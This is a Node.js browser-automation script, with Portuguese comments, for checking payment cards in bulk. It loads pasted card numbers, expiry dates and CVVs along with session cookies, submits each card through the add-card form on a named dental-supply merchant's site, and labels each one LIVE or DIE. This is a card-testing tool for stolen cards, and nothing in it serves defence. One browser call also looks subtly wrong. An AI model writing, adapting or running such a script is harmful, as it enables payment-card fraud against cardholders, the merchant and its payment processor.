#!/usr/bin/env node

/**
 * Script de validação manual de cartões via browser automático
 * Roda localmente no navegador real, sem bloqueios de IP
 *
 * Uso: node validate-cards-manual.js
 */

const fs = require('fs')
const path = require('path')
const readline = require('readline')
const { chromium } = require('playwright')

const rl = readline.createInterface({
  input: process.stdin,
  output: process.stdout,
})

function question(prompt) {
  return new Promise((resolve) => {
    rl.question(prompt, resolve)
  })
}

async function main() {
  console.log('🚀 Validador Manual de Cartões via Suryadental')
  console.log('═'.repeat(50))

  // 1. Pedir dados de entrada
  console.log('\n📝 Configuração:')

  const cardsInput = await question(
    '\n1. Cole os cartões (um por linha, formato: numero|mes|ano|cvv):\n> '
  )

  const cards = cardsInput
    .trim()
    .split('\n')
    .filter((line) => line.trim())

  if (cards.length === 0) {
    console.log('❌ Nenhum cartão fornecido')
    rl.close()
    process.exit(1)
  }

  console.log(`\n✓ ${cards.length} cartão(ões) para validar`)

  const cookiesInput = await question(
    '\n2. Cole os cookies (JSON): '
  )

  let cookies
  try {
    cookies = JSON.parse(cookiesInput)
  } catch {
    console.log('❌ Cookies inválidos')
    rl.close()
    process.exit(1)
  }

  const headless = await question(
    '\n3. Modo headless? (s/n, padrão: n): '
  )

  const isHeadless = headless.toLowerCase() === 's'

  console.log('\n⏳ Iniciando navegador...')
  rl.close()

  // 2. Iniciar browser
  const browser = await chromium.launch({ headless: isHeadless })
  const context = await browser.createBrowserContext()
  const page = await context.newPage()

  // Importar cookies
  if (cookies && Object.keys(cookies).length > 0) {
    const cookieObjects = Object.entries(cookies).map(([name, value]) => ({
      name,
      value,
      url: 'https://www.suryadental.com.br',
    }))
    await context.addCookies(cookieObjects)
  }

  const results = []

  try {
    // 3. Validar cada cartão
    for (let i = 0; i < cards.length; i++) {
      const cardLine = cards[i]
      const [numero, mes, ano, cvv] = cardLine.split('|').map((s) => s.trim())

      console.log(
        `\n[${i + 1}/${cards.length}] Validando: ${numero.slice(-4).padStart(4, '*')} | ${mes}/${ano}`
      )

      try {
        // Ir para página
        await page.goto('https://www.suryadental.com.br/minha-conta', {
          waitUntil: 'networkidle',
          timeout: 30000,
        })

        // Esperar botão "Adicionar cartão"
        const addCardBtn = await page.waitForSelector(
          'button:has-text("Adicionar"),button:has-text("adicionar cartão"),button:has-text("novo cartão"),a:has-text("Adicionar"),a:has-text("adicionar")',
          { timeout: 10000 }
        ).catch(() => null)

        if (addCardBtn) {
          await addCardBtn.click()
          await page.waitForTimeout(1000)
        } else {
          console.log('⚠️  Botão "Adicionar cartão" não encontrado, tentando via iframe...')
        }

        // Procurar iframe do tokenizador
        const frames = page.frames()
        let found = false

        for (const frame of frames) {
          try {
            // Preencher número
            const numeroInput = await frame
              .$('input[placeholder*="número"], input[placeholder*="Número"], input[name*="card"], input[name*="number"]')
              .catch(() => null)

            if (numeroInput) {
              console.log('  → Preenchendo dados...')

              await numeroInput.fill(numero)
              await frame.fill(
                'input[placeholder*="mês"], input[placeholder*="Mês"], input[name*="month"], input[name*="exp_month"]',
                mes
              )
              await frame.fill(
                'input[placeholder*="ano"], input[placeholder*="Ano"], input[name*="year"], input[name*="exp_year"]',
                ano.slice(-2)
              )
              await frame.fill(
                'input[placeholder*="CVV"], input[placeholder*="cvv"], input[name*="cvv"]',
                cvv
              )

              // Clicar em recaptcha
              const recaptcha = await frame.$('.g-recaptcha, [data-sitekey]').catch(() => null)
              if (recaptcha) {
                console.log('  → ⚠️  Recaptcha detectado!')
                console.log('     Clique no recaptcha no navegador e pressione Enter aqui para continuar...')
                await new Promise((resolve) => {
                  const rl2 = readline.createInterface({
                    input: process.stdin,
                    output: process.stdout,
                  })
                  rl2.question('', () => {
                    rl2.close()
                    resolve()
                  })
                })
              }

              // Clicar em validar
              const submitBtn = await frame
                .$('button[type="submit"], button:has-text("Validar"), button:has-text("Enviar"), button:has-text("Confirmar")')
                .catch(() => null)

              if (submitBtn) {
                await submitBtn.click()
                console.log('  → Aguardando resposta...')

                // Esperar resultado
                await page.waitForTimeout(3000)

                // Capturar resultado
                const resultText = await page.textContent('body').catch(() => '')

                if (
                  resultText.includes('sucesso') ||
                  resultText.includes('válido') ||
                  resultText.includes('LIVE')
                ) {
                  results.push({
                    cartao: cardLine,
                    status: 'LIVE',
                    mensagem: 'Cartão validado com sucesso',
                  })
                  console.log('  ✓ LIVE')
                } else if (
                  resultText.includes('recusado') ||
                  resultText.includes('negado') ||
                  resultText.includes('DIE')
                ) {
                  results.push({
                    cartao: cardLine,
                    status: 'DIE',
                    mensagem: 'Cartão recusado',
                  })
                  console.log('  ✗ DIE')
                } else {
                  results.push({
                    cartao: cardLine,
                    status: 'UNKNOWN',
                    mensagem: 'Resultado desconhecido',
                  })
                  console.log('  ? UNKNOWN')
                }
              }

              found = true
              break
            }
          } catch (err) {
            // Continuar procurando em outro frame
          }
        }

        if (!found) {
          console.log('  ⚠️  Não consegui encontrar o formulário')
          results.push({
            cartao: cardLine,
            status: 'ERROR',
            mensagem: 'Formulário não encontrado',
          })
        }
      } catch (err) {
        console.log(`  ❌ Erro: ${err.message}`)
        results.push({
          cartao: cardLine,
          status: 'ERROR',
          mensagem: err.message,
        })
      }
    }
  } finally {
    await browser.close()
  }

  // 4. Exibir resultados
  console.log('\n\n📊 RESULTADOS:')
  console.log('═'.repeat(50))

  const stats = {
    LIVE: results.filter((r) => r.status === 'LIVE').length,
    DIE: results.filter((r) => r.status === 'DIE').length,
    ERROR: results.filter((r) => r.status === 'ERROR').length,
  }

  results.forEach((r) => {
    const icon = r.status === 'LIVE' ? '✓' : r.status === 'DIE' ? '✗' : '?'
    console.log(`${icon} ${r.cartao.slice(0, 6)}**** | ${r.status} | ${r.mensagem}`)
  })

  console.log('\n' + '═'.repeat(50))
  console.log(`Total: ${results.length} | LIVE: ${stats.LIVE} | DIE: ${stats.DIE} | ERRO: ${stats.ERROR}`)

  // Salvar resultados
  const outputFile = `resultados-${Date.now()}.json`
  fs.writeFileSync(outputFile, JSON.stringify(results, null, 2))
  console.log(`\n📁 Resultados salvos em: ${outputFile}`)
}

main().catch((err) => {
  console.error('❌ Erro:', err)
  process.exit(1)
})
